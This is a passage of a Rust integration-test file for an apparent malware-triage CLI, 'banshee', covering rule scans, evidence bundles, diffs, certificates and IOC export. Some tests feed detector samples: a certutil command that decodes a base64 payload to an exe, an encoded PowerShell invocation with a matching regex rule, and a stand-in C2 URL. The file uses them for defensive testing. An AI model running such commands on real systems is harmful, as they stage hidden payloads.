        .args(["rules", "builtin"])
        .assert()
        .success()
        .stdout(predicate::str::starts_with("# Banshee built-in"));

    // Joined at run time so the test source never holds the whole command.
    let sample = ["cert", "util -de", "code payload.b64 payload.exe"].concat();
    let mut scan = Command::cargo_bin("banshee").expect("binary");
    scan.args(["rules", "scan", "--builtin-rules", "--fail-on-findings"])
        .write_stdin(sample.clone())
        .assert()
        .code(1)
        .stdout(predicate::str::contains("builtin.lolbin.certutil-decode"));

    let mut conflict = Command::cargo_bin("banshee").expect("binary");
    conflict
        .args(["rules", "scan", "--builtin-rules", "--rules", "x.toml", "x"])
        .assert()
        .code(2)
        .stderr(predicate::str::contains("cannot be used with"));

    let path = temp_fixture("builtin-report.txt");
    std::fs::write(&path, &sample).expect("write sample");
    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["report", "--builtin-rules", "--format", "json"])
        .arg(&path)
        .output()
        .expect("run report");
    std::fs::remove_file(&path).expect("remove fixture");
    assert!(output.status.success());
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).expect("report JSON");
    assert_eq!(report["rule_analysis"]["rule_file"], "builtin");
    assert_eq!(report["rule_analysis"]["report"]["matched_rules"], 1);
}

#[test]
fn rules_validate_and_scan_offline_with_finding_exit_status() {
    let path = temp_fixture("rules.toml");
    std::fs::write(
        &path,
        r#"
version = 1
[[rules]]
id = "encoded-command"
description = "Encoded PowerShell command"
severity = "high"
kind = "regex"
pattern = '(?i)powershell(?:\.exe)?\s+-enc'
"#,
    )
    .expect("write rule fixture");

    let mut validate = Command::cargo_bin("banshee").expect("binary");
    validate
        .args(["rules", "validate"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Valid: yes"))
        .stdout(predicate::str::contains("Rules: 1"));

    let mut scan = Command::cargo_bin("banshee").expect("binary");
    scan.args(["rules", "scan", "--rules"])
        .arg(&path)
        .args(["--fail-on-findings", "PowerShell.exe -enc AAA"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("Matched rules: 1"))
        .stdout(predicate::str::contains("[high] encoded-command"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn rules_support_metadata_predicates_compound_conditions_and_match_caps() {
    let path = temp_fixture("compound-rules.toml");
    std::fs::write(
        &path,
        r#"
version = 1
[[rules]]
id = "compound-pe"
description = "Compound PE marker"
severity = "high"
kind = "literal"
pattern = "MARK"
min_matches = 2
max_matches = 2
category = "execution"
confidence = "medium"
references = ["internal-playbook-7"]
file_types = ["pe"]
min_entropy = 0.0
max_entropy = 8.0

[[rules.all]]
kind = "hex"
pattern = "4D 5A"

[[rules.any]]
kind = "literal"
pattern = "powershell"
case_insensitive = true
"#,
    )
    .expect("write compound rule fixture");

    let mut validate = Command::cargo_bin("banshee").expect("binary");
    validate
        .args(["rules", "validate"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("category=execution"))
        .stdout(predicate::str::contains("conditions=all:1/any:1"));

    let mut scan = Command::cargo_bin("banshee").expect("binary");
    scan.args(["rules", "scan", "--rules"])
        .arg(&path)
        .arg("MZ PowerShell MARK MARK MARK")
        .assert()
        .success()
        .stdout(predicate::str::contains("[high] compound-pe"))
        .stdout(predicate::str::contains("file_type=pe"))
        .stdout(predicate::str::contains("conditions: all 1/1; any 1/1"))
        .stdout(predicate::str::contains(
            "match count truncated at configured/safety limit",
        ));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn evidence_bundle_is_atomic_redacted_force_guarded_and_verifiable() {
    let root = temp_fixture("evidence-root");
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir(&root).expect("create evidence root");
    let sample = root.join("sample.txt");
    let rules = root.join("rules.toml");
    let bundle = root.join("case-evidence");
    std::fs::write(
        &sample,
        b"host=example.com\napi_key = super-secret-value-123456\n",
    )
    .expect("write evidence sample");
    std::fs::write(
        &rules,
        "version = 1\n[[rules]]\nid = \"example-domain\"\nkind = \"literal\"\npattern = \"example.com\"\n",
    )
    .expect("write evidence rules");

    let mut create = Command::cargo_bin("banshee").expect("binary");
    create
        .args(["evidence", "create"])
        .arg(&sample)
        .arg("--rules")
        .arg(&rules)
        .arg("--output")
        .arg(&bundle)
        .assert()
        .success()
        .stdout(predicate::str::contains("Created evidence bundle:"))
        .stdout(predicate::str::contains("Source sample included: false"));
    for name in [
        "report.json",
        "report.md",
        "hashes.txt",
        "iocs.json",
        "rule-matches.json",
        "metadata.json",
        "manifest.json",
    ] {
        assert!(bundle.join(name).is_file(), "missing evidence file {name}");
    }
    assert!(!bundle.join("source-sample.bin").exists());
    let iocs = std::fs::read_to_string(bundle.join("iocs.json")).expect("read IOC evidence");
    assert!(!iocs.contains("super-secret-value-123456"));
    let rule_matches =
        std::fs::read_to_string(bundle.join("rule-matches.json")).expect("read rule evidence");
    assert!(rule_matches.contains("\"matched_rules\": 1"));

    let mut verify = Command::cargo_bin("banshee").expect("binary");
    verify
        .args(["evidence", "verify"])
        .arg(&bundle)
        .assert()
        .success()
        .stdout(predicate::str::contains("Valid: true"));

    let mut refuse = Command::cargo_bin("banshee").expect("binary");
    refuse
        .args(["evidence", "create"])
        .arg(&sample)
        .arg("--output")
        .arg(&bundle)
        .assert()
        .code(2)
        .stderr(predicate::str::contains("use --force to replace it"));

    let mut replace = Command::cargo_bin("banshee").expect("binary");
    replace
        .args(["evidence", "create"])
        .arg(&sample)
        .arg("--include-sample")
        .arg("--output")
        .arg(&bundle)
        .arg("--force")
        .assert()
        .success()
        .stdout(predicate::str::contains("Replaced existing target: true"));
    assert!(bundle.join("source-sample.bin").is_file());

    std::fs::write(bundle.join("hashes.txt"), b"tampered").expect("tamper bundle");
    let mut detect = Command::cargo_bin("banshee").expect("binary");
    detect
        .args(["evidence", "verify"])
        .arg(&bundle)
        .assert()
        .code(1)
        .stdout(predicate::str::contains("Valid: false"))
        .stdout(predicate::str::contains("hashes.txt"));

    let ordinary = root.join("ordinary-directory");
    std::fs::create_dir(&ordinary).expect("create ordinary directory");
    std::fs::write(ordinary.join("keep.txt"), b"keep").expect("write ordinary file");
    let mut protect = Command::cargo_bin("banshee").expect("binary");
    protect
        .args(["evidence", "create"])
        .arg(&sample)
        .arg("--output")
        .arg(&ordinary)
        .arg("--force")
        .assert()
        .code(2)
        .stderr(predicate::str::contains(
            "manifest.json bundle marker is missing",
        ));
    assert_eq!(
        std::fs::read(ordinary.join("keep.txt")).expect("read protected file"),
        b"keep"
    );

    std::fs::remove_dir_all(root).expect("remove evidence root");
}

#[test]
fn diff_compares_reports_and_verified_bundles_without_source_samples() {
    let root = temp_fixture("diff-root");
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir(&root).expect("create diff root");
    let left_sample = root.join("left.txt");
    let right_sample = root.join("right.txt");
    let left_report = root.join("left-report.json");
    let right_report = root.join("right-report.json");
    let left_bundle = root.join("left-bundle");
    let right_bundle = root.join("right-bundle");
    std::fs::write(&left_sample, b"host=one.example\n").expect("write left sample");
    std::fs::write(&right_sample, b"host=two.example\nmarker=changed\n")
        .expect("write right sample");

    for (sample, report) in [(&left_sample, &left_report), (&right_sample, &right_report)] {
        let mut command = Command::cargo_bin("banshee").expect("binary");
        command
            .arg("report")
            .arg(sample)
            .args(["--format", "json", "--output"])
            .arg(report)
            .assert()
            .success();
    }
    for (sample, bundle) in [(&left_sample, &left_bundle), (&right_sample, &right_bundle)] {
        let mut command = Command::cargo_bin("banshee").expect("binary");
        command
            .args(["evidence", "create"])
            .arg(sample)
            .arg("--output")
            .arg(bundle)
            .assert()
            .success();
        assert!(!bundle.join("source-sample.bin").exists());
    }

    std::fs::remove_file(&left_sample).expect("remove left source");
    std::fs::remove_file(&right_sample).expect("remove right source");

    let mut reports = Command::cargo_bin("banshee").expect("binary");
    reports
        .arg("diff")
        .arg(&left_report)
        .arg(&right_report)
        .arg("--json")
        .assert()
        .code(1)
        .stdout(predicate::str::contains("\"has_changes\": true"))
        .stdout(predicate::str::contains("\"iocs_added\": 1"))
        .stdout(predicate::str::contains("\"iocs_removed\": 1"))
        .stdout(predicate::str::contains("\"kind\": \"report_json\""));

    let mut identical = Command::cargo_bin("banshee").expect("binary");
    identical
        .arg("diff")
        .arg(&left_report)
        .arg(&left_report)
        .assert()
        .success()
        .stdout(predicate::str::contains("Changes: false"));

    let mut bundles = Command::cargo_bin("banshee").expect("binary");
    bundles
        .arg("diff")
        .arg(&left_bundle)
        .arg(&right_bundle)
        .arg("--json")
        .assert()
        .code(1)
        .stdout(predicate::str::contains("\"kind\": \"evidence_bundle\""));

    let incompatible = root.join("incompatible.json");
    std::fs::write(&incompatible, b"{\"schema_version\":2}").expect("write incompatible report");
    let mut schema = Command::cargo_bin("banshee").expect("binary");
    schema
        .arg("diff")
        .arg(&left_report)
        .arg(&incompatible)
        .assert()
        .code(2)
        .stderr(predicate::str::contains(
            "incompatible report schema versions",
        ));

    std::fs::remove_dir_all(root).expect("remove diff root");
}

#[test]
fn analyze_reads_raw_gzip_files() {
    let path = temp_fixture("analysis.gz");
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder
        .write_all(b"aGVsbG8= source=8.8.8.8")
        .expect("compress");
    std::fs::write(&path, encoder.finish().expect("finish gzip")).expect("write fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["analyze", "--file"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Binary format: gzip"))
        .stdout(predicate::str::contains("IOCs: 1"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn report_combines_file_content_iocs_and_hashes() {
    let path = temp_fixture("unified-report.txt");
    std::fs::write(&path, b"source=8.8.8.8 payload=aGVsbG8=").expect("write report fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .arg("report")
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Banshee unified report"))
        .stdout(predicate::str::contains("SHA-256:"))
        .stdout(predicate::str::contains("IOCs: 1"))
        .stdout(predicate::str::contains("Local rules: not requested"));

    let mut json = Command::cargo_bin("banshee").expect("binary");
    json.arg("report")
        .arg(&path)
        .args(["--format", "json"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"schema_version\": 1"))
        .stdout(predicate::str::contains("\"status\": \"not_requested\""))
        .stdout(predicate::str::contains("\"sha256\""));

    let mut markdown = Command::cargo_bin("banshee").expect("binary");
    markdown
        .arg("report")
        .arg(&path)
        .args(["--format", "markdown"])
        .assert()
        .success()
        .stdout(predicate::str::contains("# Banshee unified report"))
        .stdout(predicate::str::contains("## Findings"))
        .stdout(predicate::str::contains("not a malware verdict"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn report_applies_optional_rules_and_finding_exit_status() {
    let sample = temp_fixture("report-rule-sample.txt");
    let rules = temp_fixture("report-rules.toml");
    std::fs::write(&sample, b"PowerShell.exe -enc AAA").expect("write sample fixture");
    std::fs::write(
        &rules,
        r#"
version = 1
[[rules]]
id = "encoded-command"
description = "Encoded PowerShell command"
severity = "high"
kind = "regex"
pattern = '(?i)powershell(?:\.exe)?\s+-enc'
"#,
    )
    .expect("write rule fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .arg("report")
        .arg(&sample)
        .arg("--rules")
        .arg(&rules)
        .arg("--fail-on-findings")
        .assert()
        .code(1)
        .stdout(predicate::str::contains("Local rules: 1 loaded; 1 matched"))
        .stdout(predicate::str::contains("[high] local rule"));

    std::fs::remove_file(sample).expect("remove sample fixture");
    std::fs::remove_file(rules).expect("remove rule fixture");
}

#[test]
fn timeline_merges_embedded_and_file_system_times() {
    let root = temp_fixture("timeline");
    std::fs::create_dir_all(&root).expect("create fixture directory");
    let mail = root.join("mail.eml");
    std::fs::write(
        &mail,
        "From: a@example.com\r\nTo: b@example.com\r\nSubject: s\r\nDate: Fri, 16 Oct 2026 09:12:44 +0200\r\n\r\nbody\r\n",
    )
    .expect("write mail fixture");

    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .arg("timeline")
        .arg(&root)
        .args(["--format", "json"])
        .output()
        .expect("run timeline");
    assert!(output.status.success());
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).expect("timeline JSON");
    assert_eq!(report["files"], 1);
    let events = report["events"].as_array().expect("events");
    assert_eq!(events[0]["event"], "email Date header");
    assert_eq!(events[0]["time"], "2026-10-16T07:12:44Z");
    assert!(events.iter().any(|event| event["event"] == "file modified"));

    let mut missing = Command::cargo_bin("banshee").expect("binary");
    missing
        .args(["timeline"])
        .arg(root.join("absent.bin"))
        .assert()
        .code(2)
        .stdout(predicate::str::contains("Unreadable:"));
    std::fs::remove_dir_all(root).expect("remove fixture");
}

#[test]
fn scan_reports_known_good_files_without_analyzing_them() {
    let root = temp_fixture("scan-known-good");
    let samples = root.join("samples");
    std::fs::create_dir_all(&samples).expect("create fixture directories");
    std::fs::write(samples.join("clean.txt"), b"hello").expect("write clean fixture");
    std::fs::write(
        samples.join("other.txt"),
        b"https://files.example.net/a.zip",
    )
    .expect("write other fixture");
    // SHA-256 of "hello", in sha256sum layout, plus a comment.
    let list = root.join("known.txt");
    std::fs::write(
        &list,
        "# vendor baseline\n2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824  clean.txt\n",
    )
    .expect("write list");

    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .arg("scan")
        .arg(&samples)
        .arg("--known-good")
        .arg(&list)
        .args(["--format", "json"])
        .output()
        .expect("run scan");
    assert!(output.status.success());
    let report: serde_json::Value = serde_json::from_slice(&output.stdout).expect("scan JSON");
    assert_eq!(report["summary"]["known_good"], 1);
    assert_eq!(report["summary"]["analyzed"], 1);
    let clean = report["results"]
        .as_array()
        .unwrap()
        .iter()
        .find(|result| result["path"] == "clean.txt")
        .expect("clean result");
    assert_eq!(clean["status"], "known_good");
    assert!(clean.get("report").is_none());

    let mut empty = Command::cargo_bin("banshee").expect("binary");
    empty
        .arg("scan")
        .arg(&samples)
        .arg("--known-good")
        .arg(samples.join("other.txt"))
        .assert()
        .code(2)
        .stderr(predicate::str::contains(
            "contains no MD5, SHA-1 or SHA-256",
        ));
    std::fs::remove_dir_all(root).expect("remove fixture");
}

#[test]
fn scan_is_non_recursive_by_default_and_applies_glob_filters_in_path_order() {
    let root = temp_fixture("scan-filter-root");
    let nested = root.join("nested");
    std::fs::create_dir_all(&nested).expect("create scan fixture directories");
    std::fs::write(root.join("b.bin"), b"binary").expect("write b fixture");
    std::fs::write(root.join("a.txt"), b"alpha").expect("write a fixture");
    std::fs::write(nested.join("c.txt"), b"charlie").expect("write c fixture");

    let mut shallow = Command::cargo_bin("banshee").expect("binary");
    shallow
        .arg("scan")
        .arg(&root)
        .args(["--include", "*.txt"])
        .assert()
        .success()
        .stdout(predicate::str::contains("[analyzed] a.txt"))
        .stdout(predicate::str::contains("[skipped] b.bin"))
        .stdout(predicate::str::contains("nested/c.txt").not())
        .stdout(predicate::str::contains(
            "Summary: 2 discovered; 1 analyzed",
        ));

    let mut recursive = Command::cargo_bin("banshee").expect("binary");
    let output = recursive
        .arg("scan")
        .arg(&root)
        .args(["--recursive", "--include", "*.txt"])
        .output()
        .expect("run recursive scan");
    assert!(output.status.success());
    let stdout = String::from_utf8(output.stdout).expect("UTF-8 output");
    let a = stdout.find("[analyzed] a.txt").expect("a result");
    let b = stdout.find("[skipped] b.bin").expect("b result");
    let c = stdout
        .find("[analyzed] nested/c.txt")
        .expect("nested result");
    assert!(a < b && b < c, "scan results must be path sorted");

    std::fs::remove_dir_all(root).expect("remove scan fixture");
}

#[test]
fn scan_enforces_limits_and_emits_structured_jsonl_records() {
    let root = temp_fixture("scan-limit-root");
    std::fs::create_dir_all(&root).expect("create scan fixture directory");
    std::fs::write(root.join("a.txt"), b"12345").expect("write a fixture");
    std::fs::write(root.join("b.txt"), b"67890").expect("write b fixture");

    let mut per_file = Command::cargo_bin("banshee").expect("binary");
    per_file
        .arg("scan")
        .arg(&root)
        .args(["--max-file-size", "4B"])
        .assert()
        .success()
        .stdout(predicate::str::contains("[skipped] a.txt"))
        .stdout(predicate::str::contains("exceeds per-file limit 4"));

    let mut total = Command::cargo_bin("banshee").expect("binary");
    total
        .arg("scan")
        .arg(&root)
        .args(["--max-total-size", "5B", "--format", "jsonl"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"type\":\"scan_start\""))
        .stdout(predicate::str::contains("\"type\":\"file\""))
        .stdout(predicate::str::contains("\"type\":\"summary\""))
        .stdout(predicate::str::contains(
            "\"total_size_limit_reached\":true",
        ));

    let mut file_count = Command::cargo_bin("banshee").expect("binary");
    file_count
        .arg("scan")
        .arg(&root)
        .args(["--max-files", "1", "--format", "json"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"files_omitted_by_limit\": 1"))
        .stdout(predicate::str::contains("\"file_limit_reached\": true"));

    std::fs::remove_dir_all(root).expect("remove scan fixture");
}

#[test]
fn scan_keeps_partial_results_and_returns_two_for_analysis_failures() {
    let root = temp_fixture("scan-partial-root");
    std::fs::create_dir_all(&root).expect("create scan fixture directory");
    std::fs::write(root.join("a-good.txt"), b"ordinary text").expect("write good fixture");
    std::fs::write(root.join("b-broken.zip"), b"PK\x03\x04broken").expect("write bad fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .arg("scan")
        .arg(&root)
        .assert()
        .code(2)
        .stdout(predicate::str::contains("[analyzed] a-good.txt"))
        .stdout(predicate::str::contains("[failed] b-broken.zip"))
        .stdout(predicate::str::contains("1 failed"));

    std::fs::remove_dir_all(root).expect("remove scan fixture");
}

#[test]
fn cert_inspect_reports_extensions_and_key_size_from_der() {
    let (leaf, _) = certificate_chain_fixture();
    let path = temp_fixture("leaf.der");
    std::fs::write(&path, leaf.der()).expect("write certificate fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["cert", "inspect"])
        .arg(&path)
        .arg("--json")
        .assert()
        .success()
        .stdout(predicate::str::contains("\"format\": \"DER\""))
        .stdout(predicate::str::contains("\"public_key_bits\": 256"))
        .stdout(predicate::str::contains("DNS:banshee.test"))
        .stdout(predicate::str::contains("server_auth"))
        .stdout(predicate::str::contains("digital_signature"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn cert_chain_verifies_leaf_and_self_signed_root() {
    let (leaf, root) = certificate_chain_fixture();
    let path = temp_fixture("chain.pem");
    std::fs::write(&path, format!("{}{}", leaf.pem(), root.pem()))
        .expect("write certificate chain fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["cert", "chain"])
        .arg(&path)
        .assert()
        .success()
        .stdout(predicate::str::contains("Certificates: 2"))
        .stdout(predicate::str::contains(
            "Link 0 -> 1: issuer/subject match=true; signature=valid; CA authorized=true",
        ))
        .stdout(predicate::str::contains(
            "All supplied links valid and ordered: true",
        ))
        .stdout(predicate::str::contains(
            "Last certificate self-signature: valid",
        ))
        .stdout(predicate::str::contains("Trust status: not evaluated"));

    std::fs::remove_file(path).expect("remove fixture");
}

#[test]
fn cert_chain_rejects_reversed_order() {
    let (leaf, root) = certificate_chain_fixture();
    let path = temp_fixture("reversed-chain.pem");
    std::fs::write(&path, format!("\n{}{}", root.pem(), leaf.pem()))
        .expect("write reversed certificate chain fixture");

    let mut command = Command::cargo_bin("banshee").expect("binary");
    command
        .args(["cert", "chain"])
        .arg(&path)
        .arg("--json")
        .assert()
        .success()
        .stdout(predicate::str::contains("\"ordered_leaf_to_root\": false"))
        .stdout(predicate::str::contains("\"issuer_subject_match\": false"));

    std::fs::remove_file(path).expect("remove fixture");
}

fn certificate_chain_fixture() -> (rcgen::Certificate, CertifiedIssuer<'static, KeyPair>) {
    let mut root_name = DistinguishedName::new();
    root_name.push(DnType::CommonName, "Banshee Test Root");
    let mut root_params = CertificateParams::default();
    root_params.distinguished_name = root_name;
    root_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    root_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
    let root =
        CertifiedIssuer::self_signed(root_params, KeyPair::generate().expect("generate root key"))
            .expect("generate root certificate");

    let mut leaf_name = DistinguishedName::new();
    leaf_name.push(DnType::CommonName, "banshee.test");
    let mut leaf_params =
        CertificateParams::new(vec!["banshee.test".to_owned()]).expect("leaf parameters");
    leaf_params.distinguished_name = leaf_name;
    leaf_params.is_ca = IsCa::ExplicitNoCa;
    leaf_params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
    leaf_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
    let leaf_key = KeyPair::generate().expect("generate leaf key");
    let leaf = leaf_params
        .signed_by(&leaf_key, &root)
        .expect("generate leaf certificate");

    (leaf, root)
}

#[test]
fn report_and_scan_emit_sarif_logs() {
    let directory = temp_fixture("sarif-dir");
    std::fs::create_dir_all(&directory).expect("create directory");
    let sample = directory.join("sample.txt");
    std::fs::write(
        &sample,
        b"PowerShell.exe -enc AAAA http://sarif.example.test/x\n",
    )
    .expect("write sample");

    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .arg("report")
        .arg(&sample)
        .args(["--format", "sarif"])
        .output()
        .expect("run report");
    assert!(output.status.success());
    let log: serde_json::Value = serde_json::from_slice(&output.stdout).expect("SARIF JSON");
    assert_eq!(log["version"], "2.1.0");
    let results = log["runs"][0]["results"].as_array().expect("results");
    assert!(!results.is_empty());
    assert!(
        results[0]["ruleId"]
            .as_str()
            .expect("rule")
            .starts_with("banshee/")
    );
    assert!(results[0]["locations"][0]["physicalLocation"]["artifactLocation"]["uri"].is_string());

    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .arg("scan")
        .arg(&directory)
        .args(["--format", "sarif"])
        .output()
        .expect("run scan");
    assert!(output.status.success());
    let log: serde_json::Value = serde_json::from_slice(&output.stdout).expect("SARIF JSON");
    assert_eq!(log["runs"][0]["tool"]["driver"]["name"], "Banshee");
    assert!(
        !log["runs"][0]["results"]
            .as_array()
            .expect("results")
            .is_empty()
    );

    std::fs::remove_dir_all(directory).expect("remove fixture");
}

#[test]
fn behavior_extracts_network_iocs_from_vespdex_reports_with_event_positions() {
    let directory = std::env::temp_dir().join(format!("banshee-behavior-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&directory);
    std::fs::create_dir_all(&directory).expect("create temp dir");
    let sha = "a".repeat(64);
    let report_path = directory.join("behavior.json");
    std::fs::write(
        &report_path,
        serde_json::to_vec(&json!({
            "kind": "asphdex-behavior-report",
            "schemaVersion": 1,
            "caseId": "ecosystem-test-01",
            "sampleSha256": sha,
            "source": "vespdex",
            "events": [
                { "timestamp": "2026-11-29T10:00:00Z", "kind": "file-write", "detail": "ignored.example.org" },
                { "timestamp": "2026-11-29T10:00:01Z", "kind": "dns-query", "detail": "example.org" },
                { "timestamp": "2026-11-29T10:00:02Z", "kind": "network-connection", "detail": "192.0.2.1" }
            ]
        }))
        .expect("serialize behavior"),
    )
    .expect("write behavior");

    let output = Command::cargo_bin("banshee")
        .expect("binary")
        .arg("behavior")
        .arg(&report_path)
        .output()
        .expect("run behavior");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let parsed: serde_json::Value = serde_json::from_slice(&output.stdout).expect("behavior JSON");
    assert_eq!(parsed["sample_sha256"], sha);
    assert_eq!(parsed["event_count"], 3);
    let mut pairs: Vec<(String, u64)> = parsed["observables"]["iocs"]
        .as_array()
        .expect("iocs")
        .iter()
        .map(|i| {
            (
                i["value"].as_str().unwrap().to_string(),
                i["first_line"].as_u64().unwrap(),
            )
        })
        .collect();
    pairs.sort();
    assert_eq!(
        pairs,
        vec![("192.0.2.1".to_string(), 3), ("example.org".to_string(), 2),]
    );

    let indicators_path = directory.join("behavior-iocs.json");
    std::fs::write(&indicators_path, &output.stdout).expect("write indicators JSON");

    let stix = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["export"])
        .arg(&indicators_path)
        .args(["--format", "stix"])
        .output()
        .expect("export stix");
    assert!(
        stix.status.success(),
        "{}",
        String::from_utf8_lossy(&stix.stderr)
    );
    let stix_val: serde_json::Value = serde_json::from_slice(&stix.stdout).expect("stix JSON");
    assert_eq!(stix_val["type"], "bundle");
    assert_eq!(stix_val["objects"].as_array().expect("objects").len(), 4);

    let stdin_run = Command::cargo_bin("banshee")
        .expect("binary")
        .args([
            "behavior",
            "-",
            "--only",
            "domain",
            "--event-kind",
            "dns-query",
        ])
        .write_stdin(std::fs::read(&report_path).expect("read behavior"))
        .output()
        .expect("run stdin behavior");
    assert!(
        stdin_run.status.success(),
        "{}",
        String::from_utf8_lossy(&stdin_run.stderr)
    );
    let stdin_val: serde_json::Value =
        serde_json::from_slice(&stdin_run.stdout).expect("stdin JSON");
    let stdin_iocs = stdin_val["observables"]["iocs"].as_array().expect("iocs");
    assert_eq!(stdin_iocs.len(), 1);
    assert_eq!(stdin_iocs[0]["value"], "example.org");
    assert_eq!(stdin_iocs[0]["first_line"], 2);

    std::fs::remove_dir_all(directory).expect("cleanup");
}

#[test]
fn export_defanged_and_scan_ioc_summary_work_standalone() {
    let directory = temp_fixture("banshee-defang-pivot");
    let _ = std::fs::remove_dir_all(&directory);
    std::fs::create_dir(&directory).expect("create fixture dir");

    let file_a = directory.join("a.txt");
    let file_b = directory.join("b.txt");
    std::fs::write(
        &file_a,
        "beacon https://c2.example.invalid/stage\nbackup 203.0.113.5\n",
    )
    .expect("write a");
    std::fs::write(
        &file_b,
        "secondary 203.0.113.5\napi_key=super-secret-pivot-token-999999\n",
    )
    .expect("write b");

    // 1) Cross-file `scan --ioc-summary` in JSON and text modes (skipping redacted secrets).
    let json_scan = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["scan"])
        .arg(&directory)
        .args(["--ioc-summary", "--format", "json"])
        .output()
        .expect("scan json");
    assert!(
        json_scan.status.success(),
        "{}",
        String::from_utf8_lossy(&json_scan.stderr)
    );
    let parsed_scan: serde_json::Value =
        serde_json::from_slice(&json_scan.stdout).expect("scan JSON");
    let pivots = parsed_scan["ioc_summary"]
        .as_array()
        .expect("ioc_summary array");
    assert!(!pivots.iter().any(|p| p["kind"] == "secret"));
    let shared_ip = pivots
        .iter()
        .find(|p| p["value"] == "203.0.113.5")
        .expect("shared IP pivot");
    assert_eq!(shared_ip["file_count"], 2);
    assert_eq!(shared_ip["total_occurrences"], 2);

    let text_scan = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["scan"])
        .arg(&directory)
        .args(["--ioc-summary"])
        .output()
        .expect("scan text");
    assert!(text_scan.status.success());
    let text_out = String::from_utf8_lossy(&text_scan.stdout);
    assert!(text_out.contains("IOC summary:"), "{text_out}");
    assert!(text_out.contains("files=2"), "{text_out}");

    // 2) `export --format defanged` from a report JSON.
    let report_path = directory.join("a-report.json");
    let rep = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["report"])
        .arg(&file_a)
        .args(["--format", "json"])
        .output()
        .expect("report json");
    assert!(rep.status.success());
    std::fs::write(&report_path, &rep.stdout).expect("write report json");

    let defanged = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["export"])
        .arg(&report_path)
        .args(["--format", "defanged"])
        .output()
        .expect("export defanged");
    assert!(
        defanged.status.success(),
        "{}",
        String::from_utf8_lossy(&defanged.stderr)
    );
    let defanged_text = String::from_utf8_lossy(&defanged.stdout);
    assert!(
        defanged_text.contains("hxxps://c2[.]example[.]invalid/stage"),
        "{defanged_text}"
    );
    assert!(
        defanged_text.contains("203[.]0[.]113[.]5"),
        "{defanged_text}"
    );

    // 3) `behavior` extracts JA3/JA4 and `export --format ioc-txt|misp` handles them.
    let beh_path = directory.join("kinedex-capture.json");
    std::fs::write(
        &beh_path,
        serde_json::json!({
            "schemaVersion": 1,
            "caseId": "beh-ja4",
            "sampleSha256": "d".repeat(64),
            "source": "kinedex-dry-run",
            "events": [
                {
                    "timestamp": "2026-11-30T10:00:00Z",
                    "kind": "network-connection",
                    "detail": "tls-sni:c2.example.invalid [ja3_hash=0123456789abcdef0123456789abcdef ja4_hash=t13d1516h2_8daaf6152771_e5627efa2ab1]"
                }
            ]
        })
        .to_string(),
    )
    .expect("write capture");
    let beh_out = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["behavior"])
        .arg(&beh_path)
        .args(["--json"])
        .output()
        .expect("run behavior");
    assert!(beh_out.status.success());
    let beh_json: serde_json::Value = serde_json::from_slice(&beh_out.stdout).expect("beh json");
    assert_eq!(
        beh_json["tls_fingerprints"]["ja4"][0],
        "t13d1516h2_8daaf6152771_e5627efa2ab1"
    );

    let beh_ind_path = directory.join("behavior-ja4-ind.json");
    std::fs::write(&beh_ind_path, &beh_out.stdout).expect("write behavior ind");
    let ioc_txt_out = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["export"])
        .arg(&beh_ind_path)
        .args(["--format", "ioc-txt"])
        .output()
        .expect("export ioc-txt");
    assert!(ioc_txt_out.status.success());
    let ioc_txt_str = String::from_utf8_lossy(&ioc_txt_out.stdout);
    assert!(ioc_txt_str.contains("c2.example.invalid"));
    assert!(ioc_txt_str.contains("t13d1516h2_8daaf6152771_e5627efa2ab1"));

    let misp_out = Command::cargo_bin("banshee")
        .expect("binary")
        .args(["export"])
        .arg(&beh_ind_path)
        .args(["--format", "misp"])
        .output()
        .expect("export misp");
    assert!(misp_out.status.success());
    let misp_str = String::from_utf8_lossy(&misp_out.stdout);
    assert!(misp_str.contains("ja3-fingerprint-md5"));
    assert!(misp_str.contains("TLS JA4 fingerprint"));

    // 4) `timeline --format jsonl` streams valid NDJSON lines per event.
    let eml_path = directory.join("sample.eml");
    std::fs::write(
        &eml_path,
